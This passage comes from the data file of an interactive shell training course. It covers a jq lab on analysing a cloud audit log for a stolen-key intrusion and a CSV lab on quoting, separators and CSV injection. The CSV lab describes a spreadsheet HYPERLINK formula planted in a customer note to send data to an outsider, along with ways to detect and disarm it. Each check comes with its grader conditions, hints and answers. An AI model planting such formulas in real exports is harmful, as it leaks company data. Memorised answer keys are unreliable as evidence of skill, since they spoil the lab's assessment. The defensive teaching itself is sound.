~/mails.txt</code>"],learnHtml:"People with failed events should hear from you: was that you? The log knows names, the other file knows addresses. <code>INDEX</code> turns the list of people into a directory in which you can look up a name.",answer:{cmds:["jq -r --slurpfile p people.json '($p[0] | INDEX(.name)) as $dir | select(.ok | not) | $dir[.user.name].mail // empty' cloud.json | sort -u > ~/mails.txt"]},titleHtml:"<code>people.json</code> knows the mail addresses. Write the mail address of every <strong>person</strong> with a failed event to <code>~/mails.txt</code>, each one once"},{id:"safe",title:'The trainers want the log for a course. Write `~/course.json` with one event per line, without `source_ip`, and with `"user": "someone"` instead of the real user',type:"simulated_state",condition:'lines(/home/learner/course.json, 416) && json(/home/learner/course.json) && !has(/home/learner/course.json, /source_ip|svc-|mary|paige|lily/) && has(/home/learner/course.json, /^\\{"id":"ev-0001",.*"user":"someone"/)',see:{t:"Build a new object",id:"s-build-a-new-object"},near:[{k:"if",cond:'has(/home/learner/course.json, /"name":"someone"/)',html:"The whole user should become the text someone: <code>.user = &quot;someone&quot;</code>."},{k:"if",cond:"has(/home/learner/course.json, /^\\{\\n/)",html:"One event per line, please. Add <code>-c</code>."},{k:"if",cond:"exists(/home/learner/course.json) && has(/home/learner/course.json, /source_ip/)",html:"The addresses are still in there. <code>del(.source_ip)</code> removes them."}],hints:["One filter deletes a key, another one sets a value.","<code>del(.source_ip)</code> and <code>.user = &quot;someone&quot;</code>, with a pipe between them.","<code>jq -c &#39;del(.source_ip) | .user = &quot;someone&quot;&#39; cloud.json &gt; ~/course.json</code>"],learnHtml:"Real logs make the best exercises, but they tell a lot about real people. So remove what is not needed, and replace what identifies somebody. You will learn much more about this in lab 15.",answer:{cmds:[`jq -c 'del(.source_ip) | .user = "someone"' cloud.json > ~/course.json`]},titleHtml:"The trainers want the log for a course. Write <code>~/course.json</code> with one event per line, without <code>source_ip</code>, and with <code>&quot;user&quot;: &quot;someone&quot;</code> instead of the real user"},{id:"script",title:"Write `~/who.sh`: it takes an address and prints the different actions of this address, each one once. Test it with 198.51.100.201 and with 192.0.2.10",detail:"Hand the address to jq with `--arg`, not by building the filter from pieces.",type:"simulated_state",condition:"has(/home/learner/who.sh, /--arg\\s/) && said(/who\\.sh 198\\.51\\.100\\.201/, /iam\\.CreateUser/) && said(/who\\.sh 192\\.0\\.2\\.10\\b/, /console\\.Login/) && !has(/home/learner/who.sh, /198\\.51\\.100\\.201/)",see:{t:"jq in a script",id:"s-jq-in-a-script"},near:[{k:"if",cond:"has(/home/learner/who.sh, /198\\.51\\.100\\.201/)",html:"The address should not stand in the script. Take it from <code>$1</code>."},{k:"if",cond:"exists(/home/learner/who.sh) && !has(/home/learner/who.sh, /--arg/)",html:"Hand the address to jq with <code>--arg ip &quot;$1&quot;</code>."},{k:"if",cond:"has(/home/learner/who.sh, /--arg/) && !tried(/who\\.sh 1/)",html:"Now run it: <code>~/who.sh 198.51.100.201</code>. If permission is denied, use <code>chmod +x ~/who.sh</code>."},{k:"if",cond:"said(/who\\.sh 198/, /CreateUser/) && !tried(/who\\.sh 192/)",html:"That works. Now the second one: <code>~/who.sh 192.0.2.10</code>."}],hints:["In the script, <code>$1</code> is the address. Hand it over: <code>--arg ip &quot;$1&quot;</code>.","In the filter, use <code>$ip</code>: <code>select(.source_ip == $ip) | .action</code>. Then <code>sort -u</code>.","Copy the script from the lesson into <code>~/who.sh</code>, then <code>chmod +x ~/who.sh</code>, <code>~/who.sh 198.51.100.201</code> and <code>~/who.sh 192.0.2.10</code>."],learnHtml:"The next time, you will ask the same question about another address. With <code>--arg</code>, the address stays a value, whatever is in it. Glued into the filter, a quote in the address could change the filter: an injection.",answer:{cmds:[`printf '%s\\n' '#!/bin/bash' "jq -r --arg ip \\"\\$1\\" 'select(.source_ip == \\$ip) | .action' ~/cloud.json | sort -u" > ~/who.sh`,"chmod +x ~/who.sh","~/who.sh 198.51.100.201","~/who.sh 192.0.2.10"]},titleHtml:"Write <code>~/who.sh</code>: it takes an address and prints the different actions of this address, each one once. Test it with 198.51.100.201 and with 192.0.2.10",detailHtml:"Hand the address to jq with <code>--arg</code>, not by building the filter from pieces."}],flags:[],quiz:[{id:"q1",prompt:"`cloud.json` has one object per line. Why do you need `-s` for `group_by`?",options:["group_by works on one array, and `-s` builds it","`-s` sorts the events, and group_by needs a sorted file","`-s` makes jq silent","Without `-s`, jq stops after the first line"],correct:0,explanation:"s stands for slurp. Without it, the filter runs for each event alone, and there is nothing to group.",promptHtml:"<code>cloud.json</code> has one object per line. Why do you need <code>-s</code> for <code>group_by</code>?",optionsHtml:["group_by works on one array, and <code>-s</code> builds it","<code>-s</code> sorts the events, and group_by needs a sorted file","<code>-s</code> makes jq silent","Without <code>-s</code>, jq stops after the first line"],explHtml:"s stands for slurp. Without it, the filter runs for each event alone, and there is nothing to group."},{id:"q2",prompt:"What does `map(.size)` do?",options:["It sorts the array by size, from small to big","It draws a map of the values","It adds up all sizes","It applies the filter to every entry and gives a new array"],correct:3,explanation:"`map(f)` is short for `[.[] | f]`. To add up, use `map(.size) | add`.",promptHtml:"What does <code>map(.size)</code> do?",optionsHtml:["It sorts the array by size, from small to big","It draws a map of the values","It adds up all sizes","It applies the filter to every entry and gives a new array"],explHtml:"<code>map(f)</code> is short for <code>[.[] | f]</code>. To add up, use <code>map(.size) | add</code>."},{id:"q3",prompt:'Why `--arg ip "$1"` instead of `"...== \\"$1\\""` in a script?',options:["It hides the address from other users of the server","Without it, jq cannot compare texts at all","It is faster with big files, because jq reads less","A strange value cannot change the filter"],correct:3,explanation:"With `--arg`, the value stays a value. Glued into the filter, it could be read as code. The same idea protects databases from injection.",promptHtml:"Why <code>--arg ip &quot;$1&quot;</code> instead of <code>&quot;...== \\&quot;$1\\&quot;&quot;</code> in a script?",optionsHtml:["It hides the address from other users of the server","Without it, jq cannot compare texts at all","It is faster with big files, because jq reads less","A strange value cannot change the filter"],explHtml:"With <code>--arg</code>, the value stays a value. Glued into the filter, it could be read as code. The same idea protects databases from injection."},{id:"q4",prompt:"`@csv` complains: object is not valid in a csv row. What is wrong?",options:["One of the values is an object, not a text or number","The file has too many rows","The commas are missing in the input file","CSV is only allowed with `-c`"],correct:0,explanation:"Choose a single value, for example `.user.name` instead of `.user`.",promptHtml:"<code>@csv</code> complains: object is not valid in a csv row. What is wrong?",optionsHtml:["One of the values is an object, not a text or number","The file has too many rows","The commas are missing in the input file","CSV is only allowed with <code>-c</code>"],explHtml:"Choose a single value, for example <code>.user.name</code> instead of <code>.user</code>."},{id:"q5",prompt:"The stranger tried `audit.StopLogging`. Why is that a serious sign, although it failed?",options:["It means that the log is full","It deletes all events of the last days, even if it fails","It is a normal part of every backup","It shows the intent to work without being seen"],correct:3,explanation:"Nobody needs to switch off the audit log for normal work. A good rule raises an alarm for the attempt alone.",promptHtml:"The stranger tried <code>audit.StopLogging</code>. Why is that a serious sign, although it failed?",optionsHtml:["It means that the log is full","It deletes all events of the last days, even if it fails","It is a normal part of every backup","It shows the intent to work without being seen"],explHtml:"Nobody needs to switch off the audit log for normal work. A good rule raises an alarm for the attempt alone."}],groups:[{title:"Smaller and grouped",checks:["short","group","ips","region"]},{title:"When and how much",checks:["start","dur","bytes","rights"]},{title:"Files for other people",checks:["csv","mail","safe","script"]}],walk:`<ol>
<li><code>jq -c &#39;{time, action, user: .user.name}&#39; cloud.json</code></li>
<li>The <code>group_by</code> from this lesson, with <code>&gt; ~/summary.json</code></li>
<li><code>jq -sc &#39;group_by(.user.name) | map({user: .[0].user.name, ips: map(.source_ip) | unique}) | .[]&#39; cloud.json</code></li>
<li><code>jq -r .region cloud.json | sort | uniq -c</code></li>
<li><code>jq -rs &#39;map(select(.source_ip == &quot;198.51.100.201&quot;).time) | min&#39; cloud.json</code></li>
<li><code>jq -s &#39;map(select(.source_ip == &quot;198.51.100.201&quot;).time | fromdate) | max - min&#39; cloud.json</code></li>
<li><code>jq -s &#39;map(select(.source_ip == &quot;198.51.100.201&quot; and .action == &quot;storage.GetObject&quot;).request.bytes) | add&#39; cloud.json</code></li>
<li><code>jq -r &#39;select(.source_ip == &quot;198.51.100.201&quot;) | .action&#39; cloud.json | grep -cE &#39;^iam\\.(Create|Attach)&#39;</code></li>
<li>The CSV with a header, for the stranger only</li>
<li>The two files, with <code>--slurpfile</code></li>
<li><code>jq -c &#39;del(.source_ip) | .user = &quot;someone&quot;&#39; cloud.json &gt; ~/course.json</code></li>
<li><code>~/who.sh</code>, with <code>--arg</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to build new objects, smaller and clearer than the old ones</li>
<li>How to group, count and add up</li>
<li>How to get from JSON to CSV, and from times to seconds</li>
<li>How to combine two files, and use jq in a script</li>
</ul>
<h2 id="s-build-a-new-object">Build a new object</h2>
<p>Curly braces in a filter build a new object. You decide the names and the values:</p>
<pre><code>jq -c &#39;{time, action, user: .user.name}&#39; cloud.json
</code></pre>
<p><code>{time}</code> is short for <code>{time: .time}</code>. For everything deeper, write the name yourself.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Filter</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>{a: .x, b: .y}</code></td>
<td>A new object with two keys</td>
</tr>
<tr>
<td><code>[.x, .y]</code></td>
<td>A new array with two values</td>
</tr>
<tr>
<td><code>del(.source_ip)</code></td>
<td>Everything except this key</td>
</tr>
<tr>
<td><code>.user = &quot;someone&quot;</code></td>
<td>Everything, with a new value for this key</td>
</tr>
<tr>
<td><code>.size |= . / 1024</code></td>
<td>Calculate a new value from the old one</td>
</tr>
<tr>
<td><code>. + {seen: true}</code></td>
<td>Add a key</td>
</tr>
</tbody></table></div>
<h2 id="s-everything-at-once-slurp">Everything at once: slurp</h2>
<p>In a file with one object per line, jq runs your filter for each object <strong>alone</strong>. To compare events with each other, you need all of them in one array. <code>-s</code> (slurp) does that.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>On an array</th>
<th>Gives</th>
</tr>
</thead>
<tbody><tr>
<td><code>length</code></td>
<td>The number of entries</td>
</tr>
<tr>
<td><code>map(f)</code></td>
<td>A new array: <code>f</code> applied to every entry</td>
</tr>
<tr>
<td><code>map(select(test))</code></td>
<td>Only the entries that pass</td>
</tr>
<tr>
<td><code>add</code></td>
<td>The sum. Texts are joined</td>
</tr>
<tr>
<td><code>min</code>, <code>max</code>, <code>min_by(f)</code>, <code>max_by(f)</code></td>
<td>The smallest, the biggest</td>
</tr>
<tr>
<td><code>sort</code>, <code>sort_by(f)</code>, <code>reverse</code></td>
<td>In order</td>
</tr>
<tr>
<td><code>unique</code>, <code>unique_by(f)</code></td>
<td>Each value once</td>
</tr>
<tr>
<td><code>first</code>, <code>last</code>, <code>.[0:10]</code></td>
<td>Parts of it</td>
</tr>
</tbody></table></div>
<p><code>map(select(.ok).time)</code> first chooses, then takes the time. That is the same as <code>map(select(.ok) | .time)</code>.</p>
<h2 id="s-group">Group</h2>
<p><code>group_by(.user.name)</code> sorts the entries into piles. The result is an array of arrays: one pile for each name. With <code>map</code>, you make one object from each pile:</p>
<pre><code>jq -s &#39;group_by(.user.name)
       | map({user: .[0].user.name,
              events: length,
              failed: map(select(.ok | not)) | length})&#39; cloud.json
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>In one pile</th>
</tr>
</thead>
<tbody><tr>
<td><code>.[0].user.name</code></td>
<td>The name, taken from the first entry. It is the same in all</td>
</tr>
<tr>
<td><code>length</code></td>
<td>How many entries</td>
</tr>
<tr>
<td><code>map(select(...)) | length</code></td>
<td>How many of them pass a test</td>
</tr>
<tr>
<td><code>map(.source_ip) | unique</code></td>
<td>Which different addresses</td>
</tr>
</tbody></table></div>
<p>Learn this one by heart. Nearly every question of the form &quot;how many per ...&quot; is a <code>group_by</code> with a <code>map</code> behind it.</p>
<h2 id="s-time">Time</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Filter</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>&quot;2026-11-18T01:20:11Z&quot; | fromdate</code></td>
<td>Seconds since 1970</td>
</tr>
<tr>
<td><code>1794993246 | todate</code></td>
<td>Back into a readable form</td>
</tr>
<tr>
<td><code>now</code></td>
<td>The time at this moment</td>
</tr>
<tr>
<td><code>strptime(&quot;%d/%b/%Y:%H:%M:%S %z&quot;) | mktime</code></td>
<td>Read another format</td>
</tr>
</tbody></table></div>
<p><code>fromdate</code> wants exactly this form, with <code>T</code> and <code>Z</code>. The length of an incident is then <code>max - min</code>.</p>
<p>Times in this form can also be compared as text, because the biggest unit comes first. <code>min</code> works even without <code>fromdate</code>.</p>
<h2 id="s-from-json-to-csv">From JSON to CSV</h2>
<pre><code>jq -r &#39;[.time, .action, .ok] | @csv&#39; cloud.json
</code></pre>
<p><code>@csv</code> turns an <strong>array of simple values</strong> into one line of CSV. It puts texts into quotes and doubles the quotes inside of them, so you do not have to think about commas. <code>-r</code> is needed, otherwise you get CSV inside of a JSON text.</p>
<p>A header comes first, as an array of its own. With <code>-s</code>, both fit into one filter:</p>
<pre><code>jq -rs &#39;[&quot;time&quot;, &quot;action&quot;], (.[] | [.time, .action]) | @csv&#39; cloud.json
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Filter</th>
<th>For</th>
</tr>
</thead>
<tbody><tr>
<td><code>@csv</code></td>
<td>Spreadsheets</td>
</tr>
<tr>
<td><code>@tsv</code></td>
<td>awk, cut, sort</td>
</tr>
<tr>
<td><code>@sh</code></td>
<td>A shell command, with safe quotes</td>
</tr>
<tr>
<td><code>@base64</code>, <code>@base64d</code></td>
<td>Encode, decode</td>
</tr>
<tr>
<td><code>@uri</code></td>
<td>A part of a web address</td>
</tr>
</tbody></table></div>
<h2 id="s-two-files">Two files</h2>
<p><code>--slurpfile name file</code> reads a second file into the variable <code>$name</code>, always as an array of everything in it. <code>INDEX(.name)</code> turns a list into a directory with names, so that you can look something up:</p>
<pre><code>jq -r --slurpfile p people.json &#39;
    ($p[0] | INDEX(.name)) as $dir
    | select(.ok | not) | $dir[.user.name].mail // empty&#39; cloud.json | sort -u
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>... as $dir</code></td>
<td>Keep a value under a name</td>
</tr>
<tr>
<td><code>$dir[.user.name]</code></td>
<td>Look up the entry with this name</td>
</tr>
<tr>
<td><code>// empty</code></td>
<td>If there is nothing, print nothing. <code>// &quot;?&quot;</code> would print a question mark</td>
</tr>
</tbody></table></div>
<h2 id="s-jq-in-a-script">jq in a script</h2>
<p>Never glue a value from outside into the filter. If it contains a quote, it can change what the filter does. Hand it over with <code>--arg</code>:</p>
<pre><code>#!/bin/bash
jq -r --arg ip &quot;$1&quot; &#39;select(.source_ip == $ip) | .action&#39; ~/cloud.json | sort -u
</code></pre>
<p>Inside of the filter, <code>$ip</code> is a variable of jq, always a text. For a number, use <code>--argjson</code>. The filter stays in single quotes.</p>
<p><code>jq -e</code> sets the exit code: 0 if the last result was neither false nor null. So a script can ask a question, like with <code>grep -q</code>.</p>
<h2 id="s-what-the-numbers-say">What the numbers say</h2>
<p>A stolen key of a service leaves a pattern: another address, another region, another hour. First come questions (who am I, what can I see), then the data, and then a new way in: a new account with full rights. At the end, somebody tries to switch off the log. If you find such a chain, the first steps are: lock the key <strong>and</strong> everything that was created with it, keep the logs, and tell the people responsible for the data.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://jqlang.org/manual/#builtin-operators-and-functions" target="_blank" rel="noopener noreferrer">The jq manual: builtin operators and functions</a></li>
<li><a href="https://www.rfc-editor.org/rfc/rfc4180" target="_blank" rel="noopener noreferrer">RFC 4180: the CSV format</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"11-csv",title:"CSV done right",summary:"The simplest format of all, and the most misread one. Names with commas, cells with line ends, a sum that is a hundred times too big, and a formula that steals data.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["csv","data","spreadsheets","injection"],objectives:["Read and write CSV with proper tools","Convert between separators","Find and repair broken rows","Recognise and disarm formulas in cells"],standards:{cwe:["CWE-1236"],owasp:["CSV Injection"],mitre_attack:["T1204.002"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["csvs"],apps:["terminal","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From: Lily",body:"Three exports from three programs: ~/customers.csv, ~/orders.csv and ~/import.csv. My spreadsheet shows nonsense, and once it even asked me to open a web page!",icon:"report"}},checks:[{id:"count",title:"`wc -l customers.csv` says 14. How many customers are really in the file?",type:"answer_submitted",prompt:"Number",accept:["12","twelve"],see:{t:"Rules that few people know",id:"s-rules-that-few-people-know"},near:[{k:"ans",v:"13",html:"You left out the header. But one note goes over two lines, so there is one customer less."},{k:"ans",v:"14",html:"These are lines. The header is one of them, and one note takes two."}],hints:["Open the file with <code>cat</code>. One of the customers has a note over two lines.","<code>csvstat</code> has an option that prints only the number of rows.","<code>csvstat --count customers.csv</code> prints <strong>12</strong>."],learnHtml:"A value in quotes may contain a line end. So one customer can take two lines, and the header is a line too. <code>csvstat</code> understands the quotes and counts rows, not lines.",answer:{v:"12"},titleHtml:"<code>wc -l customers.csv</code> says 14. How many customers are really in the file?"},{id:"look",title:"Show `customers.csv` as a table that people can read",type:"simulated_state",condition:"said(/csvlook/, /\\| Miller, Sons & Co\\. +\\|/)",see:{t:"csvkit",id:"s-csvkit"},near:[{k:"cmd",re:"^column -s,",fl:"",html:"<code>column</code> also splits at commas inside of quotes. Use <code>csvlook</code>."}],hints:["The command is called csvlook.","Give it the name of the file.","<code>csvlook customers.csv</code>"],learnHtml:"<code>csvlook</code> draws a table in the terminal. That is a quick look without a spreadsheet, and it is safer: nothing in the file is run, whatever it contains.",answer:{cmds:["csvlook customers.csv"]},titleHtml:"Show <code>customers.csv</code> as a table that people can read"},{id:"mails",title:"`cut -d, -f3` gives wrong results here. Write the column `email` to `~/emails.txt`, with a tool that understands quotes",type:"simulated_state",condition:"has(/home/learner/emails.txt, /^(email\\n)?k\\.arden@arden\\.example\\ns\\.lawson@burke\\.example\\nh\\.osborn@osborn\\.example\\n(\\S+@\\S+\\n){8}post@polar\\.example\\n$/)",see:{t:"csvkit",id:"s-csvkit"},near:[{k:"if",cond:'has(/home/learner/emails.txt, /Burke Ltd"/)',html:"Here you see it: a piece of a name instead of an address. Use <code>csvcut -c email</code>."},{k:"if",cond:"has(/home/learner/emails.txt, /then send/)",html:"The note over two lines got into it. Use <code>csvcut -c email</code>."}],hints:["First compare: <code>cut -d, -f3 customers.csv</code>. Which line is wrong?","<code>csvcut -c</code> takes the name of a column.","<code>csvcut -c email customers.csv &gt; ~/emails.txt</code>"],learnHtml:"<code>cut</code> sees a comma and cuts, also in the middle of &quot;Lawson, Burke Ltd&quot;. Then an address of a customer disappears, and nobody notices. <code>csvcut</code> takes columns by name and respects the quotes.",answer:{cmds:["csvcut -c email customers.csv > ~/emails.txt"]},titleHtml:"<code>cut -d, -f3</code> gives wrong results here. Write the column <code>email</code> to <code>~/emails.txt</code>, with a tool that understands quotes"},{id:"german",title:"Write only the customers from Germany (`DE`) to `~/de.csv`, still as CSV with the header",type:"simulated_state",condition:'lines(/home/learner/de.csv, 3) && has(/home/learner/de.csv, /^id,company,email,country,note\\n3007,"Miller, Sons & Co\\.",/)',see:{t:"csvkit",id:"s-csvkit"},near:[{k:"if",cond:"exists(/home/learner/de.csv) && !has(/home/learner/de.csv, /^id,/)",html:"The header is missing. <code>csvgrep</code> keeps it."},{k:"if",cond:"has(/home/learner/de.csv, /^\\| /)",html:"That is a table for the screen. Leave out <code>csvlook</code>."}],hints:["Choose rows by the column <code>country</code>.","<code>-c</code> names the column, <code>-m</code> the text.","<code>csvgrep -c country -m DE customers.csv &gt; ~/de.csv</code>"],learnHtml:"grep would find DE anywhere in the line, and lose the header. <code>csvgrep</code> looks only into one column and keeps the first line, so the result is a complete CSV file again.",answer:{cmds:["csvgrep -c country -m DE customers.csv > ~/de.csv"]},titleHtml:"Write only the customers from Germany (<code>DE</code>) to <code>~/de.csv</code>, still as CSV with the header"},{id:"sep",title:"`orders.csv` comes from another program and has semicolons. Write a version with commas to `~/orders-std.csv`",type:"simulated_state",condition:'lines(/home/learner/orders-std.csv, 41) && has(/home/learner/orders-std.csv, /^"?order"?,"?customer"?,"?amount"?,"?date"?\\n"?7001"?,"?3010"?,"4551,89",/)',see:{t:"Other separators",id:"s-other-separators"},near:[{k:"if",cond:"has(/home/learner/orders-std.csv, /\\d,\\d+,\\d+,\\d\\d,\\d\\d\\./)",html:"You replaced every semicolon, but the amounts have a comma too. Now there is one column too many. <code>csvformat</code> sets the quotes."},{k:"if",cond:"has(/home/learner/orders-std.csv, /;/)",html:"There are still semicolons. Tell csvformat about them: <code>-d &#39;;&#39;</code>."},{k:"cmd",re:"-d ; ",fl:"",html:"The shell takes the semicolon as the end of the command. Put it into quotes: <code>-d &#39;;&#39;</code>."}],hints:["Say which separator the file has: <code>-d &#39;;&#39;</code>. The quotes are for the shell.","<code>csvformat</code> writes commas if you do not say anything else.","<code>csvformat -d &#39;;&#39; orders.csv &gt; ~/orders-std.csv</code>"],learnHtml:"Spreadsheets in many countries write semicolons, because the comma is needed for the decimals. <code>csvformat</code> reads one form and writes the other one. It puts the amounts into quotes, because they contain a comma.",answer:{cmds:["csvformat -d ';' orders.csv > ~/orders-std.csv"]},titleHtml:"<code>orders.csv</code> comes from another program and has semicolons. Write a version with commas to <code>~/orders-std.csv</code>"},{id:"sum",title:"What is the sum of all orders, with two decimals? Careful: the comma in the amounts is a decimal sign",type:"answer_submitted",prompt:"Sum, for example 1234.56",accept:["110233.81","110,233.81","110.233,81","110233,81"],see:{t:"Other separators",id:"s-other-separators"},near:[{k:"ans",v:"11,023,381",html:"Exactly a hundred times too big! The comma was read as a thousands separator. Use awk, or <code>-L de_DE</code>."},{k:"ans",v:"11023381",html:"Exactly a hundred times too big! The comma was read as a thousands separator. Use awk, or <code>-L de_DE</code>."},{k:"ans",v:"110215",html:"awk stopped at the comma and lost the cents. Replace it with a dot first: <code>sub(/,/, &quot;.&quot;, $3)</code>."}],hints:["Look at the biggest amounts. Can 40 orders make eleven million?","With awk: <code>sub(/,/, &quot;.&quot;, $3)</code> replaces the comma, then add up as usual. The separator is <code>-F&#39;;&#39;</code>.","<code>csvstat --sum -c amount -L de_DE orders.csv</code>, or awk as in the lesson. The sum is <strong>110233.81</strong>."],learnHtml:"This mistake has cost real money. <code>csvstat</code> takes the comma for a thousands separator and gives you eleven million, without any warning. So replace it with a dot, or name the language. And always compare the result with a few rows of the file.",answer:{v:"110233.81"},titleHtml:"What is the sum of all orders, with two decimals? Careful: the comma in the amounts is a decimal sign"},{id:"bad",title:"`import.csv` should have three columns. How many rows are broken?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Broken rows",id:"s-broken-rows"},near:[{k:"ans",v:"3",html:"The Blue Anchor has strange quotes, but they are right, and it has three columns."}],hints:["How many columns does the header have? Which rows have another number?","<code>awk -F, &#39;NF != 3&#39; import.csv</code> prints the rows that do not have three.","It prints the rows of Lawson and Miller. These are <strong>2</strong>."],learnHtml:"The program that wrote this file forgot the quotes. Two names contain a comma, so their rows have one column too many, and a part of the name slips into the next column. Counting columns finds them.",answer:{v:"2"},titleHtml:"<code>import.csv</code> should have three columns. How many rows are broken?"},{id:"fix",title:"Repair them. Write a correct version to `~/import-fixed.csv`",type:"simulated_state",condition:'lines(/home/learner/import-fixed.csv, 8) && has(/home/learner/import-fixed.csv, /\\n3002,"Lawson, Burke Ltd",08-5550122\\n/) && has(/home/learner/import-fixed.csv, /\\n3007,"Miller, Sons & Co\\.",030-5550133\\n?$/) && has(/home/learner/import-fixed.csv, /\\n3006,"The ""Blue Anchor""",/)',see:{t:"Broken rows",id:"s-broken-rows"},near:[{k:"if",cond:"exists(/home/learner/import-fixed.csv) && has(/home/learner/import-fixed.csv, /Lawson Burke/)",html:"You removed the comma. It is a part of the name. Put quotes around it instead."},{k:"if",cond:"exists(/home/learner/import-fixed.csv) && has(/home/learner/import-fixed.csv, /3007,M/)",html:"Miller, Sons &amp; Co. still needs its quotes."},{k:"if",cond:"exists(/home/learner/import-fixed.csv) && has(/home/learner/import-fixed.csv, /3002,L/)",html:"Lawson, Burke Ltd still needs its quotes."}],hints:["<code>cp import.csv ~/import-fixed.csv</code>, and then repair the copy with nano or in the Text Editor. Or use sed.","The two names need double quotes around them, from the first letter to the last.","<code>sed -e &#39;s/Lawson, Burke Ltd/&quot;&amp;&quot;/&#39; -e &#39;s/Miller, Sons &amp; Co\\./&quot;&amp;&quot;/&#39; import.csv &gt; ~/import-fixed.csv</code>"],learnHtml:"Only the quotes are missing. You can set them in an editor or with sed, where <code>&amp;</code> stands for the text that was found. Do not remove the commas: they belong to the names.",answer:{cmds:[`sed -e 's/Lawson, Burke Ltd/"&"/' -e 's/Miller, Sons & Co\\./"&"/' import.csv > ~/import-fixed.csv`,"csvlook ~/import-fixed.csv"]},titleHtml:"Repair them. Write a correct version to <code>~/import-fixed.csv</code>"},{id:"ghost",title:"One order belongs to a customer that does not exist. What is its number?",detail:"Join the orders with the customers, and keep all orders.",type:"answer_submitted",prompt:"Order number",accept:["7018"],see:{t:"Join",id:"s-join"},near:[{k:"ans",v:"3099",html:"That is the number of the customer who does not exist. The order stands in front of it."},{k:"cmd",re:"^csvjoin (?!.*--(left|outer))",fl:"",html:"Without <code>--left</code>, the order without a customer disappears."}],hints:["Use your file <code>~/orders-std.csv</code>. The columns are called <code>customer</code> in one file and <code>id</code> in the other one.","<code>csvjoin --left -I -c customer,id ~/orders-std.csv customers.csv</code>, and then look for an empty company.","<code>csvjoin --left -I -c customer,id ~/orders-std.csv customers.csv | csvgrep -c company -r &#39;^$&#39;</code> shows order <strong>7018</strong>."],learnHtml:"An order without a customer is a mistake or a fraud. <code>--left</code> keeps every order, even if no customer fits, and then the name of the company is empty. An empty cell matches the pattern <code>^$</code>.",answer:{v:"7018"},titleHtml:"One order belongs to a customer that does not exist. What is its number?",detailHtml:"Join the orders with the customers, and keep all orders."},{id:"evil",title:"In `customers.csv`, one cell would send data to a stranger when somebody opens the file and clicks. What is the id of this customer?",type:"answer_submitted",prompt:"Id",accept:["3011"],see:{t:"A table that attacks",id:"s-a-table-that-attacks"},near:[{k:"ans",v:"3008",html:"This one only calculates 2+5. Perhaps somebody was testing whether formulas work. Look for the one with a web address."}],hints:["Look for notes that begin with an equals sign.","<code>csvgrep -c note -r &#39;^=&#39; customers.csv</code> shows two of them. Which one has a web address in it?","The cell with <code>=HYPERLINK(...)</code> belongs to customer <strong>3011</strong>."],learnHtml:"Somebody typed a formula into the field for notes. In a spreadsheet, it looks like a link to an open invoice. It takes the content of another cell with it. Whoever opens the export and clicks sends data to a stranger, from inside of the company.",answer:{v:"3011"},titleHtml:"In <code>customers.csv</code>, one cell would send data to a stranger when somebody opens the file and clicks. What is the id of this customer?"},{id:"safe",title:"Disarm the file: write `~/customers-safe.csv`, in which every cell that begins with `=` has a `'` in front of it. Nothing else changes",type:"simulated_state",condition:`lines(/home/learner/customers-safe.csv, 14) && has(/home/learner/customers-safe.csv, /,DE,"?'=2\\+5/) && has(/home/learner/customers-safe.csv, /,SE,"'=HYPERLINK\\(""http/) && has(/home/learner/customers-safe.csv, /"Miller, Sons & Co\\."/)`,see:{t:"A table that attacks",id:"s-a-table-that-attacks"},near:[{k:"if",cond:"has(/home/learner/customers-safe.csv, /u'=/)",html:"You also changed an equals sign in the middle of the address. Only the start of a cell counts."},{k:"if",cond:`has(/home/learner/customers-safe.csv, /'"=/)`,html:"The <code>&#39;</code> stands before the quote sign, so the quote is now a part of the text. It belongs behind it: <code>&quot;&#39;=</code>."},{k:"if",cond:"exists(/home/learner/customers-safe.csv) && !has(/home/learner/customers-safe.csv, /HYPERLINK/)",html:"The cell is gone. It should stay, but as harmless text."}],hints:["A cell begins after a comma, perhaps with a <code>&quot;</code>. Then comes the <code>=</code>.","With sed: find <code>,(&quot;?)=</code> and write <code>,\\1&#39;=</code>. Use double quotes around the command, because it contains a single quote.","<code>sed -E &quot;s/,(\\&quot;?)=/,\\1&#39;=/&quot; customers.csv &gt; ~/customers-safe.csv</code>"],learnHtml:"With a <code>&#39;</code> in front, the spreadsheet shows the text and does not calculate. The cell may begin with a quote sign of the CSV format, so the <code>&#39;</code> has to stand behind it. A good export does this by itself. Tell the developers.",answer:{cmds:[`sed -E "s/,(\\"?)=/,\\1'=/" customers.csv > ~/customers-safe.csv`]},titleHtml:"Disarm the file: write <code>~/customers-safe.csv</code>, in which every cell that begins with <code>=</code> has a <code>&#39;</code> in front of it. Nothing else changes"},{id:"json",title:"The new website wants JSON. Convert `customers.csv` to `~/customers.json`",type:"simulated_state",condition:'json(/home/learner/customers.json) && has(/home/learner/customers.json, /"company":\\s*"The \\\\"Blue Anchor\\\\""/) && has(/home/learner/customers.json, /post@polar\\.example/)',see:{t:"csvkit",id:"s-csvkit"},near:[{k:"if",cond:"exists(/home/learner/customers.json) && !json(/home/learner/customers.json)",html:"This is not valid JSON. Test it with <code>jq . ~/customers.json</code>."}],hints:["The program is called csvjson.","<code>-i 2</code> makes it readable. Then send the result to a file.","<code>csvjson -i 2 customers.csv &gt; ~/customers.json</code>. Test it with <code>jq . ~/customers.json</code>."],learnHtml:"From one format to the next: the header becomes the keys, each row becomes an object. The quotes are translated too, <code>&quot;&quot;</code> in CSV becomes <code>\\&quot;</code> in JSON. By hand, you would get this wrong.",answer:{cmds:["csvjson -i 2 customers.csv > ~/customers.json"]},titleHtml:"The new website wants JSON. Convert <code>customers.csv</code> to 